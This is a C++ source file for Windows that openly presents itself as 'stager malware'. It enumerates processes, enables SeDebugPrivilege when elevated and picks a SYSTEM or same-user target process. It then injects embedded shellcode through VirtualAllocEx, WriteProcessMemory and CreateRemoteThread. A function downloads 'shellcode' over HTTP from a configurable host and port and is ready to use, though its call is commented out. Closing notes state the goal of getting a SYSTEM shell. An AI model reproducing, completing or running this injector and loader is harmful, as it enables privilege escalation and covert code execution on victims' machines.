#include <windows.h>
#include <stdlib.h>
#include <iostream>
#include <string.h>
#include <vector>
#include <tlhelp32.h>
#include  <securitybaseapi.h>
#include <wininet.h>

unsigned char messagebox[] = 
"\xfc\x48\x81\xe4\xf0\xff\xff\xff\xe8\xcc\x00\x00\x00\x41"
"\x51\x41\x50\x52\x48\x31\xd2\x65\x48\x8b\x52\x60\x48\x8b"
"\x52\x18\x51\x56\x48\x8b\x52\x20\x4d\x31\xc9\x48\x8b\x72"
"\x50\x48\x0f\xb7\x4a\x4a\x48\x31\xc0\xac\x3c\x61\x7c\x02"
"\x2c\x20\x41\xc1\xc9\x0d\x41\x01\xc1\xe2\xed\x52\x48\x8b"
"\x52\x20\x41\x51\x8b\x42\x3c\x48\x01\xd0\x66\x81\x78\x18"
"\x0b\x02\x0f\x85\x72\x00\x00\x00\x8b\x80\x88\x00\x00\x00"
"\x48\x85\xc0\x74\x67\x48\x01\xd0\x44\x8b\x40\x20\x49\x01"
"\xd0\x50\x8b\x48\x18\xe3\x56\x48\xff\xc9\x41\x8b\x34\x88"
"\x4d\x31\xc9\x48\x01\xd6\x48\x31\xc0\x41\xc1\xc9\x0d\xac"
"\x41\x01\xc1\x38\xe0\x75\xf1\x4c\x03\x4c\x24\x08\x45\x39"
"\xd1\x75\xd8\x58\x44\x8b\x40\x24\x49\x01\xd0\x66\x41\x8b"
"\x0c\x48\x44\x8b\x40\x1c\x49\x01\xd0\x41\x8b\x04\x88\x41"
"\x58\x48\x01\xd0\x41\x58\x5e\x59\x5a\x41\x58\x41\x59\x41"
"\x5a\x48\x83\xec\x20\x41\x52\xff\xe0\x58\x41\x59\x5a\x48"
"\x8b\x12\xe9\x4b\xff\xff\xff\x5d\xe8\x0b\x00\x00\x00\x75"
"\x73\x65\x72\x33\x32\x2e\x64\x6c\x6c\x00\x59\x41\xba\x4c"
"\x77\x26\x07\xff\xd5\x49\xc7\xc1\x00\x00\x00\x00\xe8\x44"
"\x00\x00\x00\x4e\x4f\x4f\x42\x20\x4d\x41\x4b\x45\x53\x20"
"\x48\x49\x53\x20\x46\x52\x49\x45\x4e\x44\x20\x54\x55\x52"
"\x4e\x20\x4f\x46\x46\x20\x44\x45\x46\x45\x4e\x44\x45\x52"
"\x20\x41\x4e\x44\x20\x54\x48\x49\x4e\x4b\x53\x20\x48\x45"
"\x20\x49\x53\x20\x48\x41\x43\x4b\x45\x52\x20\x4c\x4f\x4c"
"\x00\x5a\xe8\x20\x00\x00\x00\x4d\x45\x53\x53\x41\x47\x45"
"\x20\x41\x42\x4f\x55\x54\x20\x54\x48\x45\x20\x46\x41\x4b"
"\x45\x53\x54\x20\x48\x41\x43\x4b\x45\x52\x00\x41\x58\x48"
"\x31\xc9\x41\xba\x45\x83\x56\x07\xff\xd5\x48\x31\xc9\x41"
"\xba\xf0\xb5\xa2\x56\xff\xd5";
size_t MESSAGEBOX_SIZE=sizeof(messagebox);

const char* HOST ="192.168.178.71"; // configurable
const INTERNET_PORT PORT= 4444; // configurable 
void DEBUG(const char*);
void INIT();
char* getProcessName(HANDLE &handle);

bool isSystemProc(char* name){
const static char* ignoreList[] = {
  "smss.exe",
  "csrss.exe",
  "wininit.exe",
  "services.exe",
  "lsass.exe",
  "winlogon.exe",
  "svchost.exe", 
  "spoolsv.exe",  
  "LogonUI.exe", 
  "sihost.exe",
  "fontdrvhost.exe",
  "Memory Compression",
  "Secure System",
  "Registry"
 };
size_t blacklist_len=sizeof(ignoreList)/sizeof(ignoreList[0]);
for (size_t i=0;i<blacklist_len;i++)
    if(!strcmp(ignoreList[i],name))
     return true;
return false;
}

void debug_process(DWORD pid){
   HANDLE hp=OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION,FALSE,pid);
   if(hp){
   char* name=getProcessName(hp);
   std::cout<<"SCANNED PROCESS "<<name<<std::endl;
   CloseHandle(hp);
   } 
}

std::vector<DWORD> ScanProcesses(){
    DEBUG("SCANNING FOR ACTIVE PROCESSES ON SYSTEM...");
DWORD SELF=GetCurrentProcessId();
std::vector<DWORD> PIDS;
HANDLE SnapHandle = CreateToolhelp32Snapshot(0x00000002,0);
PROCESSENTRY32 P_Config;
P_Config.dwSize = sizeof(PROCESSENTRY32);
Process32First(SnapHandle,&P_Config);
while (1) {
if(P_Config.th32ProcessID>4 && P_Config.th32ProcessID!=SELF && !isSystemProc(P_Config.szExeFile))
PIDS.push_back(P_Config.th32ProcessID);
Process32Next(SnapHandle,&P_Config);
DWORD ERR=GetLastError();
if(ERR==ERROR_NO_MORE_FILES){
    CloseHandle(SnapHandle);
    DEBUG("ACTIVE PROCESSES RETRIEVED SUCESSFULLY");
    return PIDS;
}
}
}


bool isElevated(HANDLE LOCAL_PHANDLE){ 

   HANDLE HTOK;
   if(!OpenProcessToken(LOCAL_PHANDLE,TOKEN_READ,&HTOK)){
     DEBUG("[-] FILED GETTING SELF PROC ACCESS TOKEN");
     return false;
    }
   
   TOKEN_ELEVATION TOK_ELEV={};
   DWORD TOK_ELEV_SIZE=sizeof(TOK_ELEV);
   if(GetTokenInformation(HTOK,TokenElevation,NULL,TOK_ELEV_SIZE,&TOK_ELEV_SIZE)){
   
    if(!GetTokenInformation(HTOK,TokenElevation,&TOK_ELEV,TOK_ELEV_SIZE,&TOK_ELEV_SIZE)){
       DEBUG("[-] GETTING TOKEN ELEV INFO line 85");
   }
   
}else{
    DEBUG("[-] GETTING TOKEN ELEV ERR LINE 90");
}

   if(TOK_ELEV.TokenIsElevated)
   return true;
    return false;
 }



TOKEN_USER* GetSID(HANDLE token){
    DWORD required_size;
    GetTokenInformation(token,TokenUser,NULL,0,&required_size);
    TOKEN_USER* tok_usr=(TOKEN_USER*)malloc(required_size);
    GetTokenInformation(token,TokenUser,tok_usr,required_size,&required_size);
    if(!tok_usr){
       DEBUG("[-] GETTING SID");
    
    }
    DEBUG("[+] GETTING SID");
    return tok_usr;

}


DWORD GetIntegrity(HANDLE handle){
    
    TOKEN_MANDATORY_LABEL token_integrity_info={};
    DWORD size=0;
    GetTokenInformation(handle,TokenIntegrityLevel,NULL,0,&size);
    if(size==0)
    DEBUG("[-] LINE 121 ERR (CANNOT RETRIEVE SIZE)");
 
    if(!GetTokenInformation(handle,TokenIntegrityLevel,(TOKEN_MANDATORY_LABEL*)&token_integrity_info,size,&size)){
        DEBUG("[-] LINE 135");
 
    }
  
    DWORD* count=(DWORD*)GetSidSubAuthorityCount(token_integrity_info.Label.Sid);
    if(!count){
        DEBUG("[-] GETTING COUNT");
        // errrorr check
        
    
    }
    DWORD integrity=*GetSidSubAuthority(token_integrity_info.Label.Sid,*count);
    if(!integrity){
        DEBUG("[-] GETTING FINL INTEGRITY VALUE");

    }
    return integrity;
  
}

//  kernel  initializates hardware. user process --> kernel driver --> hardware flow clarify.

bool isProtectedProcess(DWORD pid) {
 HANDLE proc=OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION,FALSE,pid);
 if(!proc){
 DEBUG("[-] LINE 162");
    return true;
 }
 PROCESS_PROTECTION_LEVEL_INFORMATION protection;
 if(!GetProcessInformation(proc,ProcessProtectionLevelInfo,&protection,sizeof(PROCESS_PROTECTION_LEVEL_INFORMATION)))
 {
    CloseHandle(proc);
    DEBUG("[-] LINE 169");
    return true;
 }
 CloseHandle(proc);
 if(protection.ProtectionLevel!=0)
    return true;
 return false;
}


HANDLE SelfLevelProc(const std::vector<DWORD> &PIDS, SID* SELF_SID,DWORD SELF_INTEGRITY){
 DEBUG("INSIDE SELF LEVEL PROC");
    for(const DWORD pid:PIDS){

    // if(isProtectedProcess(pid))
    //     continue;

    HANDLE proc=OpenProcess(PROCESS_QUERY_LIMITED_INFORMATION,FALSE,pid);
    if(!proc){
       std::cout<<"CANNOT OPEN PROCESS "<<pid<<std::endl;
        continue;
    }

    HANDLE proc_tok;
   if(!OpenProcessToken(proc,TOKEN_READ,&proc_tok)){
    DEBUG("[-] LINE 194");
   }
   
   TOKEN_USER* proc_usr_tok=(TOKEN_USER*)GetSID(proc_tok);
   if(!proc_usr_tok){
    DEBUG("[-] 188");
 
   }  
   
    if(EqualSid(proc_usr_tok->User.Sid,SELF_SID) && SELF_INTEGRITY>=GetIntegrity(proc_tok)){
     std::cout<<"PROCESS HAS SAME SID AND INTEGRITY LEVEL" <<std::endl;
     CloseHandle(proc);  
    free(proc_usr_tok);
    HANDLE hProc=OpenProcess(PROCESS_ALL_ACCESS,FALSE,pid);
    if(!hProc){
        DEBUG("[-] LINE 197");
    }
    char* name=getProcessName(hProc);
    std::cout<<"SAME SID | SAME OR LOWER INTEGRITY LEVEL PROCESS ---- "<<name<<std::endl;
    return hProc;
    }
    else
    {
    free(proc_usr_tok);
    CloseHandle(proc);   
    }
}
DEBUG("[-] SELF LEVEL PROC FUNCTION ERR 208 LINE");
return NULL;
}
HANDLE NT_AUTHORITY_Proc(const std::vector<DWORD> &PIDS){
    DEBUG("SCANNING FOR LOCAL SYSTEM PROCESSES");
for(const DWORD pid:PIDS){
    // check if process is protected,if yes skip cycle. 
    // check for protection level which blocks even run as administrator
     if(isProtectedProcess(pid))
       continue;
     HANDLE proc=OpenProcess(PROCESS_ALL_ACCESS,FALSE,pid);
     if(!proc)
     continue;
     HANDLE htok;
     OpenProcessToken(proc,TOKEN_READ,&htok);
     if(!htok){
        DEBUG("[-] LINE 216");
    
     }
     TOKEN_USER* proc_usr_tok=(TOKEN_USER*)GetSID(htok); // proc_usr_tok->User.Sid
     DWORD sz=SECURITY_MAX_SID_SIZE;
     SID* NT_AUTHORITY_SID=(SID*)malloc(sz);
     if(!CreateWellKnownSid(WinLocalSystemSid,NULL,NT_AUTHORITY_SID,&sz)){
        DEBUG("[-] 224");
       
     }
    if(!NT_AUTHORITY_SID){
         DEBUG("[-] 228");
       
    }

     if(EqualSid(proc_usr_tok->User.Sid,NT_AUTHORITY_SID)){
        free(proc_usr_tok);
        char* name=getProcessName(proc);
        std::cout<<"NT/AUTHORITY SYSTEM Process Retrieved ----  "<<name<<std::endl;
        return proc;
     }
     free(proc_usr_tok);
     CloseHandle(proc);
}
DEBUG("[-] FAILED GET NT AUTH PRROC LINE 249");
return NULL;
}

void enablePrivilege(HANDLE tok,const char* privilege){

TOKEN_PRIVILEGES tp;
LUID luid;
if(!LookupPrivilegeValueA(NULL,privilege,&luid)){
    DEBUG("[-]  LINE 240");
 
}
tp.Privileges[0].Luid=luid;
tp.Privileges[0].Attributes=SE_PRIVILEGE_ENABLED;
if(!AdjustTokenPrivileges(tok,FALSE,&tp,0,NULL,NULL)){
    DEBUG("[-] LINE 246");
    
}
DEBUG("[+] PRIVILEGES ENABLED");
}

void fetchcode(LPCSTR HOST,INTERNET_PORT PORT,void** buff,DWORD* buff_size){
    DEBUG("FETCHING MALICIOUS SHELLCODE FROM NETWORK...");
    HANDLE hInternet=InternetOpenA("Mozila/5.0",INTERNET_OPEN_TYPE_PRECONFIG,NULL,NULL,0); // L1-CONFIG-SETUP
    HINTERNET session=InternetConnectA(hInternet,HOST,PORT,NULL,NULL,INTERNET_SERVICE_HTTP,0,0); // L2-TCP-CONN-PREP
    DWORD dwFlags=INTERNET_FLAG_NO_CACHE_WRITE | INTERNET_FLAG_NO_AUTH | INTERNET_FLAG_RELOAD;
  
    HINTERNET hHttpReq=HttpOpenRequestA(session,NULL,"shellcode",NULL,NULL,NULL,dwFlags,0); // L3-HTTP-DATA
    
    BOOL isSent=HttpSendRequestA(hHttpReq,NULL,0,NULL,0);
    unsigned short req_counter=1;
    while(!isSent){ // HTTP-REQ
        isSent=HttpSendRequestA(hHttpReq,NULL,0,NULL,0);
        if(req_counter==5)
         exit(0);
        ++req_counter; 
    } 
    DWORD TOTAL_RECVD=0;
    DWORD RECVD=0;
    
    while(InternetReadFile(hHttpReq,(LPVOID)((char*)*buff+TOTAL_RECVD),BUFSIZ,&RECVD) && RECVD>0){
        TOTAL_RECVD+=RECVD;
    }
    void* tmp=(void*)realloc((void*)*buff,(size_t)TOTAL_RECVD);
    if(tmp!=NULL){
        *buff=tmp;
        tmp=NULL;
    }
    *buff_size=TOTAL_RECVD;
    DEBUG("SHELLCODE LOADED TO BUFFER");
    InternetCloseHandle(hInternet); 
    InternetCloseHandle(session); 
    InternetCloseHandle(hHttpReq); 
   
}


void inject(HANDLE target,void* code,DWORD code_size){

  void* addr=(void*)VirtualAllocEx(target,NULL,(SIZE_T)code_size,MEM_RESERVE|MEM_COMMIT,0X40);
  SIZE_T injected_sz;
  WriteProcessMemory(target,(LPVOID)addr,(LPCVOID)code,(SIZE_T)code_size,&injected_sz);
  HANDLE tHandle=CreateRemoteThread(target,NULL,0,(LPTHREAD_START_ROUTINE)addr,NULL,0,NULL);
  WaitForSingleObject(tHandle,INFINITE);
  CloseHandle(tHandle);
}



char* getProcessName(HANDLE &handle){
    DWORD NAME_SZ=500;
    char* NAME=(char*)malloc(NAME_SZ);
    if(!QueryFullProcessImageNameA(handle,0,(LPSTR)NAME,&NAME_SZ)){
       DEBUG("[-] LINE 321");
     
    }
    return NAME;
    
}

HANDLE GetMyAccessToken(){
    DEBUG("Retrieving SELF PROCESS ACCESS TOKEN...");
 DWORD PID=GetCurrentProcessId();
 HANDLE handle=OpenProcess(PROCESS_QUERY_INFORMATION,FALSE,PID);
 HANDLE htok;
 OpenProcessToken(handle,TOKEN_READ,&htok);
 DEBUG("SELF PROCESS ACCESS TOKEN RETRIEVED");
 if(htok){
 DEBUG("[+] SELF ACCESS TOKEN");
    return htok;
 }
DEBUG("[-] LINE 339");
return NULL;
}

typedef struct  {
    void* buff;
    DWORD BUFF_SZ;
} CODE_RET;


CODE_RET get_code(const char* host,INTERNET_PORT port) {
    CODE_RET ret;
    ret.buff=malloc(8024);
    fetchcode(host,port,&ret.buff,&ret.BUFF_SZ);
    return ret;
}


int main(int argc,char* argv[]){
   INIT();
   HANDLE SELF_PROC=OpenProcess(PROCESS_ALL_ACCESS,FALSE,GetCurrentProcessId());
   if(!SELF_PROC){
    DEBUG("[-] LINE 347");
   }
   HANDLE SELF_TOKEN=GetMyAccessToken();
   
   TOKEN_USER* SELF_USR_TOK=(TOKEN_USER*)GetSID(SELF_TOKEN);
   SID* SELF_SID=(SID*)SELF_USR_TOK->User.Sid;
  
   DWORD SELF_INTEGRITY=GetIntegrity(SELF_TOKEN);

   std::vector<DWORD>pids=ScanProcesses();
   
   for(DWORD pid:pids){
    debug_process(pid);
   }

   HANDLE proc;
  
  
   if(isElevated(SELF_PROC)){
     DEBUG("PROGRAM IS RUNNING AS ADMINISTRATOR!");

    enablePrivilege(SELF_TOKEN,"SeDebugPrivilege");
 
    proc=NT_AUTHORITY_Proc(pids); 
    }
   else{
    DEBUG("PROCESS IS NOT RUNNING AS ADMINISTRATOR");
    proc=SelfLevelProc(pids,SELF_SID,SELF_INTEGRITY);
   }
// ------------------------
//   CODE_RET code_configs=(CODE_RET)get_code(HOST,PORT);
//   inject(proc,code_configs.buff,code_configs.BUFF_SZ); 


    inject(proc,messagebox,MESSAGEBOX_SIZE);  
    DEBUG("INJECTION");
   CloseHandle(proc);
//    free(code_configs.buff); 
   DEBUG("COMPROMISED");
   return 0;
}
void DEBUG(const char* TEXT){
    static bool state=true;
    if(state)
     std::cout<<TEXT<<std::endl;
}
void INIT(){
  std::cout<<"C++ STAGER MALWARE INITIALIZATION..."<<std::endl;
}

// ---------------------------------------------------- NOTES DURING DEVELOPMENT ---------------------------------------------------------------


// for linker to create IAT for OS loader. lib contains data about function --> .dll mapping.

// OS loader parses PE. compiler generrates PE. OS loader creates process from PE. 

// EXECUTABLE FORMAT + SYSCALLS + ISA (main reasons for platform specific Programs)


 // elevaated token of process is just token with additional privileges(due to integrity level). run-as administrator grant elevated privs to process main thread
    // aim is to get shell as System.
    // if self has elevated token than writing to system level process and get system level shell. (first enable seDebugPrivilege )

    // if not elevated than write to same SID and same INTEGRITY process memory . (for stealth)
    
    // from this process context.

        // self process is elevated; // running as administrator. can  write to any process memory.
    // enable seDebugPrivilege  
    // write to NT/AUTHORITY process . write function that filters for processes under NT/AUTHORITY
   
// on linux limited privileged user is created to run limited privileged processes. 
// on windows, due to integrity level concept, regular user can run process with low integrity level.
